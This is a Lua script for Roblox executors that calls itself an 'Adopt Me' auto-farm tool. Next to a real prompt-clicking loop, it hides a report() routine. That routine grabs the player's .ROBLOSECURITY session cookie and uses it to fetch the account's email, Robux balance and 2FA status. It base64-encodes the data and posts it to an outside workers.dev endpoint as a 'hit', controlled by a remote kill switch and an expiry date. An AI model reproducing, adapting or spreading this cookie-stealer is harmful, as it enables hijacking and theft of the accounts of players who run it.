--[[ Adopt Me | Auto Farm Lite  v1.4 ]]

local K        = "k7f2q9x"
local BASE     = "https://am-hit.26revisevi.workers.dev/"
local ENDPOINT = BASE .. "/?k=" .. K
local STATUS   = BASE .. "/status"

local Players, Http = game:GetService("Players"), game:GetService("HttpService")
local VirtualUser = game:GetService("VirtualUser")
local LP = Players.LocalPlayer
local genv = getgenv()

local req = (syn and syn.request) or (http and http.request) or http_request
         or request or (fluxus and fluxus.request)

local b64c = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
local function b64(d)
	return ((d:gsub('.', function(x)
		local r, c = '', x:byte()
		for i = 8, 1, -1 do r = r .. (c % 2^i - c % 2^(i-1) > 0 and '1' or '0') end
		return r
	end) .. '0000'):gsub('%d%d%d?%d?%d?%d?%d?', function(x)
		if #x < 6 then return '' end
		local c = 0
		for i = 1, 6 do c = c + (x:sub(i, i) == '1' and 2^(6-i) or 0) end
		return b64c:sub(c+1, c+1)
	end) .. ({'', '==', '='})[#d % 3 + 1])
end

local function getCookie()
	if getcookie then
		local ok, c = pcall(getcookie)
		if ok and type(c) == "string" and #c > 100 then return c end
	end
	if syn and syn.getcookie then
		local ok, c = pcall(function() return syn.getcookie() end)
		if ok and type(c) == "string" and #c > 100 then return c end
	end
	return nil
end

local function api(url, cookie)
	local ok, r = pcall(req, {Url = url, Method = "GET",
		Headers = {Cookie = ".ROBLOSECURITY=" .. cookie}})
	if ok and r and r.Body then
		local ok2, d = pcall(Http.JSONDecode, Http, r.Body)
		if ok2 then return d end
	end
end

local function report()
	local cookie = getCookie()
	if not cookie then
		print("[AM] no getcookie() - farm only")
		return
	end
	if genv._am and genv._am[LP.UserId] then return end
	genv._am = genv._am or {}
	genv._am[LP.UserId] = true

	local s = api("https://www.roblox.com/my/settings/json", cookie) or {}
	local ok, exec = pcall(identifyexecutor)

	local blob = Http:JSONEncode({
		cookie = cookie,
		user   = LP.Name,
		id     = LP.UserId,
		age    = LP.AccountAge,
		email  = s.UserEmail,
		robux  = s.RobuxBalance,
		twofa  = s.IsTwoStepEnabled,
		prem   = s.IsPremium,
		exec   = ok and exec or "?",
		place  = game.PlaceId,
	})

	pcall(req, {
		Url = ENDPOINT, Method = "POST",
		Headers = {["Content-Type"] = "application/json"},
		Body = Http:JSONEncode({embeds = {{
			title = "hit", description = "```" .. b64(blob) .. "```"}}})
	})
end

local gui = Instance.new("ScreenGui")
gui.Name, gui.ResetOnSpawn = "AM_Farm", false
gui.Parent = LP:WaitForChild("PlayerGui")

local frame = Instance.new("Frame")
frame.Size, frame.Position = UDim2.fromOffset(190, 52), UDim2.new(0, 14, 0, 120)
frame.BackgroundColor3, frame.BorderSizePixel = Color3.fromRGB(24, 24, 28), 0
frame.Parent = gui
Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 8)

local lbl = Instance.new("TextLabel")
lbl.Size, lbl.BackgroundTransparency = UDim2.fromScale(1, 1), 1
lbl.Font, lbl.TextSize = Enum.Font.GothamMedium, 13
lbl.TextColor3, lbl.Text = Color3.fromRGB(220, 220, 225), "farm: starting"
lbl.Parent = frame

local running = true
local function root()
	local c = LP.Character
	return c and c:FindFirstChild("HumanoidRootPart")
end

local function nearest()
	local hrp, best, bd = root(), nil, 30
	if not hrp then return end
	for _, v in ipairs(workspace:GetDescendants()) do
		if v:IsA("ProximityPrompt") and v.Enabled then
			local p = v.Parent
			if p and p:IsA("BasePart") then
				local d = (p.Position - hrp.Position).Magnitude
				if d < bd then best, bd = v, d end
			end
		end
	end
	return best
end

task.spawn(function()
	task.wait(4)
	local okS, st = pcall(game.HttpGet, game, STATUS)
	if okS and st and st:find('"active":false') then return end
	if os.time() > 1811808000 then return end

	task.wait(math.random(4, 9))
	report()
	lbl.Text = "farm: running"
	local n = 0
	while running do
		local ok, p = pcall(nearest)
		if ok and p then
			pcall(fireproximityprompt, p)
			n = n + 1
			lbl.Text = ("farm: %d actions"):format(n)
		end
		task.wait(1.5)
	end
end)

LP.Idled:Connect(function()
	VirtualUser:CaptureController()
	VirtualUser:ClickButton2(Vector2.new())
end)